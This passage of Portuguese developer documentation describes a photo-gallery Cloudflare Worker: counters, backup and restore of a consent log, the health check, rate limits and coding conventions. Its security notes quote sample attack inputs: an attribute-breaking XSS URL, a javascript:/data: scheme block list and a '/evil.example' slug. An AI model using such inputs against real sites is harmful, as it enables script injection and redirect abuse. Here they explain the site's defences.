Todos enviam via `POST https://api.resend.com/emails` com `Authorization: Bearer <RESEND_API_KEY>`. Erros são re-lançados como `throw new Error('Resend <status>: <body>')` para o handler capturar e registrar em `emailStatus`. Sem API key, retornam `false` silenciosamente.

`from`: `Fotos <noreply@lucafchala.com>` (domínio precisa estar verificado no Resend).

---

## Métricas

Dois contadores por evento, num **Durable Object** (`Counter`, `src/counters.js`) — não no KV:

- `views:<slug>`: incrementado em cada `GET /<slug>` via `ctx.waitUntil`. HEAD, prefetch do navegador (`Sec-Purpose: prefetch`) e quem já tem o cookie `fv_<slug>` da última hora não contam.
- `drive_clicks:<slug>`: incrementado em `POST /api/track-drive`, chamado pelo botão "Ir para o Drive". Rate-limit: balde por IP, 1000 de rajada e 200/h (um evento inteiro no mesmo Wi-Fi cabe na rajada).

Desde a v2.0 há um terceiro: `gate:<modo>` — quantos acessos ao Drive o portão liberou por **modo de verificação** (`turnstile`, `email`, `noscript`; só o número, sem projeto nem IP).

Os três passam por `bumpCounter()` (`src/utils.js`), que chama `increment()` no objeto. O runtime serializa as chamadas de um mesmo objeto, então a contagem é **exata** em qualquer formato de tráfego — espalhado ou em rajada — sem nada acumulado em memória. Todos os contadores moram no MESMO objeto: chamada de Durable Object é subrequisição (50 por invocação no plano gratuito), e o painel lê tudo de uma vez. O porquê completo, e as três armadilhas que a migração ensinou, estão em `src/counters.js` e no RETOMADA §5.3.

O rate-limit do `/api/track-drive` roda depois das validações de graça (corpo, formato do slug, evento existir e não estar "em breve"), para que POST de lixo não custe escrita nenhuma; sem ele, um flood sustentado inflaria a métrica e gastaria a franquia de escrita do Durable Object.

Endpoint `/api/metrics` (auth) retorna array `[{slug, title, views, driveClicks, galeriaViews, baixarRedes, baixarMax}]` ordenado por views desc. Lê todos os contadores numa chamada só (`readCounters` → `snapshot()`), e assenta do KV, uma única vez, as chaves que o objeto ainda não conhecia (valores da era do KV).

### Série por dia (v2.0, #215)

Cada incremento soma também no **balde do dia de São Paulo** — `d:<AAAA-MM-DD>:<chave do total>`, por exemplo `d:2026-10-10:views:formatura` — na **mesma** gravação do total (um `put` com as duas chaves: ou gravam juntas, ou nenhuma). Custo, dito sem rodeio: a mesma chamada ao objeto (nenhuma subrequisição a mais por visita) e uma linha escrita a mais por contagem — no plano gratuito são 100 mil linhas/dia; um evento de 750 pessoas gasta uns 1,5 mil a mais.

- **Leitura:** `GET /api/metrics/diario?dias=N` (auth; N de 1 a 180, padrão 90) faz UMA chamada (`serie()`) e devolve os dias em ordem e, por projeto, vetores densos de visitas e de cliques alinhados a eles; projeto excluído não entra. O painel pede 180 de uma vez: o maior período (90) e os 90 anteriores, para a comparação.
- **Poda:** no primeiro incremento de cada dia, os baldes com mais de **400 dias** (`METRICAS_RETENCAO_DIAS`) são apagados — um ano inteiro e a comparação com o mesmo mês do ano anterior, sem a série crescer para sempre. Excluir um projeto apaga a série dele junto.
- **Antes da v2.0 não há série:** o histórico da era do KV existe só no total. O painel diz "a contagem por dia começou em …" e desenha esses dias em branco, não como zero.
- **Dado pessoal:** nenhum. É contagem por dia — sem IP, sem cookie, sem identificador (ver `docs/legal/ROPA.md`).
- **Testes:** `tests/metricas.test.js` (balde, poda, remove, rota, modo do portão) e, no workerd de verdade, 100 incrementos simultâneos somando +100 no total **e** no balde do dia (`tests/workers/counters.workers.test.js`).

Em paralelo, **Cloudflare Web Analytics** é opcional (controlado por `CF_ANALYTICS_TOKEN`). Quando definido, o beacon é injetado nas páginas públicas e o painel da Cloudflare mostra agregados (pageviews, dispositivos, países, referrers) sem cookies e sem tracking individual.

---

## Backup e restauração

### Download

`GET /api/backup` (auth) retorna:

```json
{
  "version": 3,
  "backupAt": "ISO date",
  "eventCount": N,
  "events": [ ... ],
  "categories": [ ... ],
  "removalRequests": [ ... ],
  "consent": {
    "tabela": "image_use_consent",
    "colunas": ["id", "created_at", "event_slug", "...", "ip", "...", "page_url"],
    "linhas": [["a1b2…", "2026-10-12T21:33:12.123Z", "formatura", "...", "203.0.113.7", "..."]],
    "total": 1014,
    "completo": true
  },
  "contas": { "rev": N, "lancamentos": [ ... ] }
}
```

`saidas` são as marcas de quem saiu da busca pelo rosto (`rosto-saiu:` com seus metadados, e `rosto-sair:`). A restauração só acrescenta as que faltam, até 500 por vez (`saidasAdded`, `saidasLeft`); nunca apaga nem troca. **Ficam fora do backup:** a agenda, as fotos (Drive), os dados do acesso só para aprovados (pedidos, pessoas, aparelhos, lista de formandos), a lista de e-mails do controle de acesso, os ajustes do indexador, as inscrições de aviso e os contadores.

`contas` (v6.11.0) é a prestação de contas inteira; não sai enquanto não houver nada lançado. Na restauração, só entram os lançamentos que ainda não existem (por `id`) e que não foram apagados depois (`contas.apagados`, até 2000 ids): nada é alterado e a página não é publicada (`contasAdded`, `contasError`).

`consent` (v3) é a tabela `image_use_consent` do D1 na forma compacta: os nomes das colunas uma vez (`id` + `CONSENT_COLS`) e cada aceite como uma lista na mesma ordem, mais recente primeiro. **O arquivo passa a ter IP, User-Agent e nome de terceiros**: guarde-o protegido e apague as cópias no prazo do registro (`docs/legal/politica-de-retencao.md`).

- **Teto de linhas** (`CONSENT_BACKUP_MAX_LINHAS` = 1500; no plano pago, `…_PAGO` = 30 000): o JSON custa CPU, e o plano gratuito dá 10 ms por requisição (~5 ms para 1000 linhas, medido). Acima do teto vão os aceites mais recentes, com `completo: false` e um `motivo`. O caminho completo, de qualquer tamanho, é o `wrangler d1 export` (`docs/RELEASE.md`).
- **Sem D1, ou com ele fora**, o backup sai assim mesmo, com `consent: { "ausente": true, "motivo": "…" }` — nunca 500, nunca seção sumida calada — e o `/api/healthz` registra a falha.
- São duas consultas ao D1 (`COUNT` e o `SELECT … LIMIT` com `raw()`), em paralelo com as leituras do KV.

Headers:
```
Content-Type: application/json
Content-Disposition: attachment; filename="fotos-backup-YYYY-MM-DD.json"
Cache-Control: no-store, …
X-Backup-Consentimento: completo | parcial | ausente
X-Backup-Contas: completo | ausente
X-Backup-Saidas: completo | ausente
```

O painel lê `X-Backup-Consentimento` e avisa no toast quando o registro veio sem nada ou só em parte; `X-Backup-Contas: ausente` avisa que a prestação de contas não pôde ser lida.

### Restore

`POST /api/backup/restore` (auth) com o JSON do backup no body (aceita **v1** só-eventos, **v2** e **v3**; arquivos reais de v1 e v2 ficam em `tests/fixtures/` e restauram com a mesma resposta de antes). Eventos via `mergeRestore`:

- Para cada evento do backup:
  - Sem `id` utilizável (`[\w-]{1,64}`) ou sem `slug` válido (formato de `validateSlug`, fora dos slugs reservados pelas rotas fixas) → **ignorado** (`skipped++`). Nem entra como novo, nem substitui um existente de mesmo id — um evento sem id não pode ser editado nem apagado pelo painel, e um slug como `/evil.example` viraria `href="//evil.example"` no card da galeria.
  - `slug` já usado por um projeto de outro `id` → **ignorado**, e o slug vai em `slugsRepetidos`: com dois no mesmo endereço, um nunca abre.
  - Se não existe no KV → adicionar (`added++`).
  - Se existe → comparar `updatedAt || createdAt`. O mais recente vence (`updated++`).
- Eventos atuais que **não** estão no backup são preservados (nunca deleta).
- **Uma foto removida a pedido continua oculta** (`reaplicaRemocoes`, `src/rota-pedidos.js`, 6.26.1, #516): o backup pode ser de antes da remoção. Vale para a foto do pedido e para as cópias que a lista do D1 conhece; quantas foram ocultadas de novo vão em `removidas`. A cópia num projeto que tinha sido excluído não está mais no D1: se voltar ao ar, o "Ainda no ar" a acusa.
- O restore é o único caminho que grava eventos sem passar por `normalizeEventFields()`, então `sanitizeRestoredEvent()` aplica o que as páginas precisam: URLs só `https` (`toHttps`), campos de texto como string e com os mesmos tetos do painel (um `"title": 2026` derrubava a galeria com 500), datas `AAAA-MM-DD` ou vazio, enums válidos e o aviso de novas fotos normalizado (horas com teto — um número absurdo virava `RangeError` na página do projeto). Campo ausente continua ausente; campo desconhecido passa intacto.

Seções v2 (opcionais, mescladas sem apagar nada): `categories` (união) e `removalRequests` (por id). Backups v2 antigos podem conter uma seção `reviews` — ela é ignorada (o recurso de avaliações foi removido).

Seção v3 `consent` (registro de consentimento): **reinserida, só acrescentando**. É a prova de aceite (LGPD), e um backup que não a devolve não salva nada no dia em que o D1 se perder. Regras (`restauraConsentimento`, `src/backup.js`):

- `INSERT OR IGNORE` por `id`: aceite que já existe **nunca é alterado** (o registro é só de inclusão), e restaurar o mesmo arquivo duas vezes não duplica nada.
- `colunas` só com nomes conhecidos, sem repetição e com as obrigatórias (`id`, `created_at`, `event_slug`, `terms_version`, `turnstile_ok`); senão a seção inteira fica de fora, com `consentError`. Coluna opcional ausente entra como `NULL`.
- Cada linha é conferida coluna a coluna (tipo, tamanho, enum, formato do `id`, data ISO UTC) e **recusada sozinha** se algo não bate (`consentRejected`) — nunca aparada: num registro de prova, valor alterado é pior que ausente. Aceite "do futuro" também é recusado; mais velho que a retenção (1825 dias) não volta (`consentExpired`), senão o restore desfaria a poda.
- Gravação em lotes de 100 por `db.batch()` (um batch conta como uma consulta no limite de 50 por invocação); o mesmo teto de linhas (1500, ou 30 000 no pago; `consentOverLimit` para o excedente). Um lote recusado para o restore do registro com `consentError` e `consentNotWritten` — os eventos já entraram, e restaurar de novo continua dali.

Resposta: `{ok:true, added, updated, skipped, total, slugsRepetidos?, removidas?, saidasAdded?, saidasLeft?, saidasError?, categories?, contasAdded?, contasError?, removalRequestsAdded?, removalRequestsLeft?, removalRequestsError?, removalRequestsSkipped?, consentAdded?, consentDuplicates?, consentRejected?, consentExpired?, consentSkipped?, consentOverLimit?, consentNotWritten?, consentMissingInBackup?, consentIncompleteBackup?, consentError?}`. O painel diz quantos foram ignorados na confirmação, e o que entrou ou não do registro.

Numa [prévia de PR](#prévia-de-pr-testar-antes-do-merge), os **pedidos de remoção e o registro de consentimento do backup ficam de fora** (`removalRequestsSkipped`, `consentSkipped`): são dados pessoais de terceiros (e-mail, telefone, IP, aparelho), e a prévia manda e-mail de verdade — resolver um pedido lá escreveria para uma pessoa real sobre um teste.

O backup completo do D1, sem teto e com o esquema, é o `npx wrangler d1 export fotos-consent --remote --output=…` (`docs/RELEASE.md`, "Backup do registro de consentimento").

---

## PWA, ícones e analytics

### PWA

- `/manifest.json` (em `handleManifest`): name "fotos · Luca F. Chala", `start_url: /`, `display: standalone`, theme/background `#0a0a0a`, ícones `/icon.svg` e PNG; existe também `/manifest-album.json`.
- As páginas, inclusive as públicas, incluem `<link rel="manifest">`.

### Ícone

`/icon.svg` é um SVG inline de 256×256: fundo `#0a0a0a` com borda arredondada (rx=48) e texto "f." centralizado em Inter 600 cor `#f0ebe5`. Cache 7 dias.

### Cloudflare Web Analytics

Quando `env.CF_ANALYTICS_TOKEN` está setado, gallery e event injetam:

```html
<script defer src="https://static.cloudflareinsights.com/beacon.min.js" data-cf-beacon='{"token":"<token>"}'></script>
```

O JSON do token é escapado com `.replace(/</g, '\\u003c')` para evitar quebrar a tag.

---

## Health check e CI

`GET /api/healthz`:

1. **Sem rate-limit** (de propósito): o `checkRateLimit` faria um *write* no KV por chamada, e o monitor de status bate aqui de forma agendada — o write por chamada não compensava o teto de 10/min (o trabalho do healthz é limitado e fica atrás da borda/DDoS da Cloudflare). Resultado: o healthz **só lê** o KV, nunca grava.
   - **Memória de 10 s por isolate (#195).** Os passos 2–6 abaixo (duas leituras de KV, o D1, o PBKDF2, o autoteste) são medidos no máximo uma vez a cada 10 s por isolate; os pedidos dentro da janela reaproveitam a medição e só `colo`, `country`, `now` e `config` são do próprio pedido. O cabeçalho `X-Healthz-Cache: hit|miss` diz qual foi o caso (cabeçalho e não campo, porque o corpo é contrato). **Só resposta `ok` é guardada:** com `ok:false` cada pedido mede de novo, para o conserto aparecer no pedido seguinte. Sem isso, ~50k pedidos anônimos esgotavam as 100k leituras de KV/dia da conta, das quais a galeria depende. O monitor (a cada 10 min) e o smoke (isolate novo a cada deploy) não veem diferença.
2. **Leitura 1/2 (KV):** `getEvents(env, true, { soKv: true })` (só o KV, sem a conferência de versão, para o tempo medido ser o dele) — uma única leitura de `events` confirma que o binding KV responde **e** que a chave principal ainda é um array válido. Reporta a contagem em `events` e o tempo em `kvLatencyMs`. (Substituiu a antiga sonda descartável `__healthz__`: a mesma leitura agora faz trabalho útil.) Se `events` existe mas não é uma lista JSON, a leitura fresca **lança**: o healthz responde `ok:false` (`kv:true`, `events:null`), toda gravação e o backup recusam com 503, e nada é regravado por cima. Para recuperar, corrigir a chave `events` no KV (ou apagá-la e restaurar um backup). As páginas públicas seguem de pé, sem projetos.
3. Se o binding `CONSENT_DB` existir, um `SELECT 1` checa o D1 (log de consentimento) e cronometra em `d1LatencyMs` — não é KV. É **best-effort**: `d1` vira `"down"` mas isso *não* derruba o `ok` (um D1 ausente/sem escopo nunca pode reprovar o deploy — ver `deploy.yml`).
4. `await hashPassword('healthcheck')` — canário do budget de CPU do Worker (não é KV). **Não cronometrado**: o Workers congela `Date.now()` durante execução síncrona, então o antigo `hashMs` era zero por construção (RETOMADA §5.9). O que prova o orçamento é o hash *completar*: se não couber, a requisição morre e o endpoint devolve 5xx.
5. **Leitura 2/2 (KV):** `cron` `{ lastRunAt, ageHours, stale }` — heartbeat gravado pelo `scheduled` em `cron:last`, que detecta um cron *silenciosamente morto*.
6. **Autoteste funcional (`selftest`) — ZERO leituras extras de KV** (roda sobre o array de `events` já carregado no passo 2, via `auditSite`): sinaliza coisas que "deram errado" e que um 500 não pegaria — `{ ok, problems[], drive: { ok, bad, live }, forms: { turnstile, resend, adminEmail }, sample }`. Detecta **links do Google Drive ausentes/inválidos** em eventos publicados (acesso ao Drive quebrado), **dados inconsistentes** (slug duplicado → rotas colidem, status fora do enum, evento sem título), e **dependências de formulário ausentes** (Turnstile/Resend/`ADMIN_EMAIL` — sem elas os formulários de suporte/remoção/Drive recusam ou não entregam envios). `sample` aponta um evento publicado saudável para o dashboard fazer deep-probe (gate do Drive + form de remoção). `auditSite` é puro e tem teste unitário.
   - **Degradações de todos os isolates (v3.11.0).** As entradas de `noteDegraded()` que entram em `problems` vêm da memória deste isolate **e** da cópia guardada na instância `degradacoes` do Durable Object `COUNTER` (`degradacoesDeTodos`, uma subrequisição; com o objeto fora, só as deste isolate). A cópia é feita no fim de cada pedido e do cron (`guardaDegradacoes`, em `waitUntil`), sem KV, no máximo uma vez por rótulo a cada 5 min por isolate, e guarda até 40 rótulos dentro da janela de 30 min. A resposta é pública: cada linha traz o rótulo e o tipo do erro; o detalhe completo só sai com a sessão do dono (e no log). Antes, o problema só aparecia se o healthz caísse no mesmo isolate que o viu.
7. **Resto do diagnóstico — ZERO leituras extras de KV:** `config` `{ resend, turnstile, consentDb, adminEmail, signing, envio, r2 }` (booleanos a partir dos bindings — segredos de produção presentes, sem vazar valores), `termsVersion`, `versaoSite` (a versão do site, `VERSAO` de `src/config.js` — o que mudou, para quem usa), `versao` `{ id, tag, em }` (qual versão do Worker respondeu, pelo binding `[version_metadata]`; `tag` é o SHA curto do commit que o deploy passa em `--tag`; `null` sem o binding), `colo`/`country` (de `request.cf`) e `now`.
   - **`contrato`** — número da versão do contrato. O contrato inteiro (nome e tipo de cada campo, os valores de `d1`, os campos que saíram de propósito e um exemplo) está em [`docs/healthz-contrato.json`](./healthz-contrato.json), a **única** cópia: `tests/healthz-contrato.test.js` reprova se o payload divergir dele em qualquer sentido (inclusive campo novo sem entrada lá), e o CI do `status.lucafchala.com` baixa o arquivo e reprova se o painel ler um campo que ele não tem. Acrescentou campo? Acrescente no arquivo. Mudou o sentido de um campo ou tirou um? Suba `contrato` (e `HEALTHZ_CONTRATO` em `src/config.js`).
8. Retorna `{ ok, kv, events, d1, … }`. `ok` é `true` (HTTP 200) só quando a lista veio **do próprio KV** e `events` é um array; caso contrário `ok:false` com HTTP 503.

   > **Por que "do próprio KV" e não só "a leitura funcionou":** com o KV fora, `getEvents()` serve de uma cópia de sobrevivência (cache do isolate, depois Cache API — ver [SECURITY.md](../SECURITY.md#the-event-list-survives-kv-being-unavailable)), então o site continua entregando as fotos. Isso é ótimo para o visitante e péssimo para o painel: sem distinguir as duas origens, o healthz diria `kv:true` no meio de uma queda e nada ficaria vermelho. Um contador de quedas comparado antes e depois da leitura resolve — ele diz se **esta** leitura veio do KV ou da cópia. Site de pé **não** pode deixar o painel verde. (O `selftest.ok` é independente do `ok` de topo — um link de Drive quebrado não derruba o healthz nem reprova o deploy; só acende o alerta no dashboard.)

**Frugal em KV:** o endpoint continua fazendo **2 leituras de KV** por chamada (`events` + `cron:last`), exatamente como antes desta expansão — a sonda `__healthz__` redundante foi trocada pelo heartbeat do cron. Contagens de backlog/categorias foram deliberadamente deixadas de fora daqui (custariam uma leitura cada e não sinalizam *falha*); um admin não configurado já é pego pela sonda `/dashboard` (503) do dashboard de status.

`ok` continua presente e com o mesmo significado — o smoke test do CI segue funcionando. (`hashMs` foi removido: era zero por construção, ver RETOMADA §5.9.) Todos os campos extras são consumidos pelo dashboard de status (`status.lucafchala.com`), que faz fetch server-side deste endpoint e disseca **cada** campo para sinalizar qualquer anomalia (cron parado, KV lento, segredo de hardening ausente) sem depender de CORS. O heartbeat do cron é puro o suficiente para ter teste unitário (`cronStale`, em `tests/index.test.js`) — e `handleHealthz()` em si (KV/D1 caindo, `cron.stale`, `config`, `selftest`) e o `scheduled()` que grava esse heartbeat têm cobertura própria em `tests/healthz.test.js`, incluindo o isolamento entre as duas tarefas de limpeza do cron (uma falhar não impede a outra nem o heartbeat).

O cron diário (`scheduled()`) agora também dispara `sendErrorAlert()` quando `pruneResolvedRemovalRequests` ou `pruneOldConsent` falha — antes só ia pro `console.error`, o que deixava uma falha de retenção visível só nos logs da Cloudflare. Isso ainda não cobre uma queda **total** do Worker (nada capturável é lançado); fechar isso exige um monitor externo, fora do Worker — item em aberto no [TODO.md](../TODO.md), ainda sem serviço decidido.

### Observabilidade (logs e traces da Cloudflare)

Configurada no bloco `[observability]` do **`wrangler.toml`** — e ela **precisa**
estar lá, não só no painel da Cloudflare.

O motivo está no próprio código do `wrangler`, no passo que grava as
configurações não-versionadas do script:

```js
// If the user hasn't specified observability assume that they want it
// disabled if they have it on. [...] will remove observability if it has
// been removed from their Wrangler configuration file
observability: worker.observability ?? { enabled: false },
```

Ou seja: **o `wrangler deploy` trata a configuração como fonte da verdade e
desliga o que não estiver declarado ali.** Como o deploy roda a cada push na
`main`, ligar observabilidade só pelo painel dura até o próximo merge — o log
para de ser gravado sem ninguém ter mexido em nada, e a descoberta vem no meio
de um incidente, exatamente quando não dá para reconstruir o histórico.

Sobre o `enabled = false` no topo com `logs` e `traces` ligados: não é
contradição. O aninhado tem precedência sobre o de cima —

```js
logs_enabled: observability?.logs?.enabled ?? observability?.enabled === true
```

— então `logs.enabled = true` vale mesmo com o topo em `false`.

| Chave | Valor | O que faz |
| --- | --- | --- |
| `logs.persist` | `true` | Grava os logs na plataforma da Cloudflare, consultáveis no painel |
| `logs.invocation_logs` | `true` | Uma linha por invocação, além do que o código escreve |
| `logs.head_sampling_rate` | `1` | 100% — o volume deste site não justifica amostrar |
| `traces.head_sampling_rate` | `0.1` | 10% — antes do corte do plano grátis de logs (1º/12/2026: 0,5 GB/dia, 7 dias) |
| `traces.persist` | `true` | Idem para traces |

O orçamento de CPU do hashing é vigiado pelo sinal real, não por um número: estourá-lo mata a requisição, então o CI reprova pelo `healthz` não voltar `ok:true` e pelo login não voltar 302. (Havia aqui um portão `hashMs > 200`; ele nunca podia reprovar, porque o Workers congela `Date.now()` durante execução síncrona — RETOMADA §5.9.) O smoke test pós-deploy (`deploy.yml`) também cobre as páginas públicas mais novas (`/sobre`, `/equipamentos`, `/termos`, `/privacidade`, `/suporte`) e os endpoints de SEO/segurança (`/sitemap.xml`, `/robots.txt`, `/llms.txt`, `/.well-known/security.txt`, `/.well-known/gpc.json`) com `check_status`, e loga (sem falhar o build) se `selftest.problems` do healthz vier não-vazio — isso é sinal de dado de evento mal configurado, não de regressão de código.

---

## Rate limiting

Dois formatos, os dois no Durable Object `RateLimiter` (`src/counters.js`), um
objeto por (chave, IP — IPv4 inteiro ou IPv6 por /64, `ipParaLimite()`). Os
dois falham **aberto** (contabilidade não derruba a entrega de fotos) e
registram no `/api/healthz`.

**Balde de fichas** — `takeToken(env, ip, key, { capacity, perHour })` →
`RateLimiter.take()`. Para os endpoints que o **público** usa, e onde o público
de um evento chega junto pelo MESMO IP (o Wi-Fi do local é um IPv4 só). O balde
aguenta a rajada até `capacity` e devolve fichas continuamente; esvaziou, a
resposta é **429 com `Retry-After` em segundos** (e `retryAfter` no corpo), e a
página espera esse tempo com contagem na tela e tenta de novo sozinha — no
máximo 5 vezes. Recusa não grava; o alarme do objeto só o apaga **cheio** (balde
cheio = balde novo, apagar não devolve ficha a ninguém).

| Endpoint | key | rajada (`capacity`) | ritmo (`perHour`) | espera quando vazio |
| --- | --- | --- | --- | --- |
| `/api/drive-link` (Turnstile) | `drive-gate` | 1500 | 1500/h | ~2,4 s |
| `/api/drive-link` (`noscript`, ad-blocker) | `drive-gate-noscript` | 300 | 300/h | ~12 s |
| `/api/drive-link` (código por e-mail) | `drive-gate-email` | 120 | 120/h | ~30 s |
| `/api/drive-code` (envio do código) | `drive-code` | 60 | 60/h | ~60 s |
| `/api/track-drive` (métrica) | `drive-click` | 1000 | 200/h | ~18 s |

**Janela fixa** — `checkRateLimit(env, ip, key, limit, windowSecs)` →
`RateLimiter.check()`. Para o que é corte seco de propósito: login, formulários
e os tetos do código por e-mail.

| Endpoint | key | limite | janela |
| --- | --- | --- | --- |
| `/api/removal-request` | `removal` | 20 | 1 h |
| `/api/suporte` | `support` | 20 | 1 h |
| `/api/drive-code` (por endereço — hash SHA-256 do e-mail, nunca o e-mail) | `drive-code-to` | 3 | 1 h |
| `/api/drive-code` (teto da conta, protege a franquia do Resend) | `drive-code-dia` | 40 | 24 h (virada UTC) |
| `/api/drive-code` (por IP, para um só não gastar o dia) | `drive-code-ip-dia` | 15 | 24 h (virada UTC) |
| `/api/entrada/codigo` (só o e-mail da lista gasta) | `entrada-code-dia` | 40 | 24 h (virada UTC) |
| `/dashboard/login` (rajada) | `login` | 10 | 10 min |
| `/dashboard/login` (sustentado) | `login-day` | 60 | 24 h |

Todos os números moram em `src/config.js` (exceto os do login, em
`handleLogin()`), com o porquê de cada um.

O login tem **dois** limites porque um só não fechava a conta: 10 por 10 min
segura a rajada, mas deixa passar ~1400 tentativas por dia do mesmo IP — folgado
demais para uma senha única. O teto diário fecha isso sem atrapalhar quem erra a
senha algumas vezes de manhã e volta à tarde.

Independente do bloqueio, falhas de login são **contadas e alertadas**: a partir
de 5 em 15 min, o dono recebe e-mail (`sendLoginAlert`, com cooldown próprio de
30 min para não virar flood). O silêncio só começa
depois de o Resend aceitar o e-mail. A contagem mora no Durable Object `RateLimiter`
(chave `login-fail`), não no KV: uma força bruta não gasta a cota de escrita
(#193). Antes desta revisão, uma força bruta era
completamente silenciosa — o rate limit segurava o volume, mas ninguém ficava
sabendo que houve tentativa.

Camadas que **não** custam KV, complementando o rate limit nos formulários
públicos: honeypot (campo isca invisível), token de formulário assinado com
idade mínima de 3 s (derruba automação que preenche e envia instantaneamente) e
supressão de mensagem duplicada no suporte (hash truncado da mensagem por IP,
TTL de 1 h).

Limitação: janela fixa (não sliding); o contador no Durable Object é atômico.

IP vem de `request.headers.get('CF-Connecting-IP')` (header injetado pelo edge da Cloudflare).

---

## O que as tabelas acima não listam

Para rota nova ou dúvida, a fonte é o roteador (`src/index.js`).

- **Rotas:** `/api/aviso/{chave,inscrever,sair}`, `/api/busca` e `/api/busca/{erro,estado,indexar,volta}`, `/api/controle/{encerrar,lista}`, `/api/editora/entrar`, `/api/galeria/{apagadas,capa,data,envio}`, `/api/previa`, `/api/rosto/{atualizar,buscar,desfazer,indexar,progresso,saidas,sair}`, `/api/video-leve`, `/destaque.js`, `/sw.js`, `/manifest-album.json`, `/og-entrenos.jpg`, `/icon-entrenos.svg`, `/apple-touch-entrenos.png`.
- **Secrets:** `AWS_ACCESS_KEY_ID`, `AWS_SECRET_ACCESS_KEY`, `ROSTO_INDEXADOR_TOKEN`, `GH_ACTIONS_TOKEN`, `PREVIA_EMAIL`.
- **Tabelas do D1:** `galeria_snapshot`, `galeria_apagadas`, `galeria_sumidas_pendentes`, `busca_foto`, `acesso_pedido`, `acesso_pessoa`, `acesso_aparelho`, `acesso_lista`, `controle_email`.
- **Chaves de KV:** `aviso:*`, `rosto-*`, `rosto:disparo:*`, `r2:uso`, as do IndexNow e as do resumo do Drive.

---

## Convenções e detalhes do código

- **PT-BR** em todo conteúdo, mensagens de erro e comentários.
- **Sem dependências runtime**. As dev deps são ferramentas: `wrangler`, `vitest` (+ `@vitest/coverage-v8` e `@cloudflare/vitest-plugin`), `eslint` (+ `@eslint/js`), `typescript` e `@cloudflare/workers-types` (só para o `npm run typecheck`).
- **`overrides` do `package.json`** (`sharp`, `undici`): fixam uma dependência *transitiva* quando a que a puxa a prende numa versão com aviso de segurança. `undici` (`^7.29.1`, 2026-10): `miniflare`, puxado pelo `wrangler` e pelo `@cloudflare/vitest-plugin`, fixa `undici@7.29.0` exato, e o `npm audit --audit-level=high` do `security.yml` reprovava os PRs. **Remova o override quando o `miniflare` publicado já trouxer `undici` ≥ 7.29.1** (confira com `npm ls undici` sem ele); override esquecido esconde aviso novo do mesmo pacote.
- **Gate de dependências (`scripts/audita-dependencias.mjs`, job "Dependências"):** o que vai ao ar (`npm audit --omit=dev`) reprova a partir de moderado. Nas ferramentas de desenvolvimento, alto ou crítico reprova quando o advisory tem versão corrigida no GitHub (`first_patched_version`); sem conserto publicado, vira aviso no resumo do job e volta a reprovar sozinho quando o conserto sair. Não há lista de exceções. Consulta ao GitHub que falha conta como "tem conserto" (falha fechada). `tests/audita-dependencias.test.js` prende a regra e que `src/` não importa pacote do npm. Origem: GHSA-fc5q-39xc-vjpf (picomatch <= 4.0.7, puxada pelo vitest), sem versão corrigida, reprovava todo PR em nov/2026.
- **Sem TypeScript**, sem JSX. Template strings + `escape()`.
- **`escape()`** (em `utils.js`) é o único mecanismo de escape de **HTML**. Use sempre que interpolar valor de usuário. JSON inline em `<script>` usa `.replace(/</g, '\\u003c').replace(/>/g, '\\u003e')` em vez de `escape()`.
- **`safeUrl()`** é coisa diferente e **não substitui** o `escape()`: é allowlist de *esquema* (deixa passar só `https:`, promove `http:`, mata `javascript:`/`data:`), e não escapa aspas — `https://x/" onload="…` passa inteiro por ela. Num atributo HTML use as duas, `escape(safeUrl(v))`; numa atribuição de propriedade no cliente (`el.href = v`) o `safeUrl()` basta, porque não há HTML sendo parseado. Nenhuma das duas sozinha cobre os dois ataques — ver `SECURITY.md`, seção *Invariants for contributors*.
- **`toCount()`** (em `utils.js`) é obrigatório ao ler contador vindo de fora do Durable Object (o KV pré-migração, um backup). Contadores são strings; um valor corrompido lido com `parseInt` cru vira `NaN`, e `String(NaN)` gravado de volta envenena o contador para sempre.
- **`generateId()`** → 16 bytes random hex (32 chars). Usado para event id e removal request id.
- **`formatDatePT(dateStr)`** → "12 de maio de 2025" (mês em português, dia/ano numéricos). Aceita `YYYY-MM-DD`; retorna string original se inválida.
- **`toHttps(url)`** → reescreve `http://` para `https://`, no-op caso contrário. Aplicado em todo URL de foto/Drive ao salvar.
- **CSS variables**: o dashboard usa seu próprio esquema (`--bg`/`--bg2`/`--bg3`/`--text`/`--text2`/`--text3`/`--accent`/`--red`/`--green`, declarado uma vez no `BASE`, herdado em todos os panels, sempre escuro). As páginas públicas têm seu próprio esquema, independente e não intercompatível com o do dashboard (`--bg-page`/`--text`/`--accent`/etc., variando um pouco por arquivo conforme o que cada um precisa), com um bloco `@media(prefers-color-scheme:light)` sobrescrevendo os valores no tema claro — ver "Páginas públicas" acima.
- **Fonte e dicas de conexão**: o Inter sai de `/fonts/` (bytes em `src/content/fonts.js`, gerado por `npm run build:fonts` a partir de `fonts/*.woff2`). Toda página chama `fontPreloadHTML()` no `<head>` e `fontFaceCSS()` no começo do `<style>`, ambas em `utils.js` — não escreva a tag nem o `@font-face` à mão numa página nova. O preload leva `crossorigin` mesmo sendo a mesma origem: busca de fonte é sempre CORS, e o browser mantém pools de conexão separados para CORS e não-CORS, então sem o atributo o arquivo desce duas vezes. O único preconnect que sobrou é o das fotos (`photoPreconnectHTML()`, sem `crossorigin`: `<img>` busca em modo não-CORS). `tests/rendered-pages.test.js` trava preload e `@font-face` apontando para o mesmo arquivo em toda página, recusa qualquer menção ao Google Fonts e recusa preconnect a host que a CSP não permite.
- **Acessibilidade**: `aria-label` nos botões de ícone do carrossel/modal, `autocomplete` apropriado nos forms, foco gerenciado nos modais.
- **Mobile-first**: media queries só para "subir" colunas/larguras. Sheets mobile saem do bottom; em ≥ 580px viram modal centralizado.

---

## Como o Drive vira foto na página

Em `src/ui/dashboard.js`, `convertDriveUrl(url)` aceita três formatos de link do Google Drive:

| Entrada | Saída |
| --- | --- |
| `https://drive.google.com/file/d/<ID>/...` | `https://lh3.googleusercontent.com/d/<ID>` |
| `https://drive.google.com/open?id=<ID>` | `https://lh3.googleusercontent.com/d/<ID>` |
| `https://drive.google.com/uc?...id=<ID>` | `https://lh3.googleusercontent.com/d/<ID>` |
| Qualquer outra URL | sem mudança |

Aplicado on-blur no campo de cada foto no form. A miniatura logo aparece (img com `onload`/`onerror`). O `lh3.googleusercontent.com/d/<ID>` é o endpoint público que serve a foto otimizada (não requer login).

Isso significa que o admin só precisa colar o link compartilhado do arquivo no Drive — a conversão é automática.

---

## Galeria própria

As fotos da pasta do Drive **dentro do site**, com visualizador e downloads
próprios (#234, #235). O upload continua sendo o Drive: a página lê a pasta que
o projeto já aponta.

**Quem vê.** Desde 29/10/2026 (v2.1.0), nos álbuns **públicos**, qualquer
visitante — sem login e sem o portão do Drive. Nos álbuns de **família** e
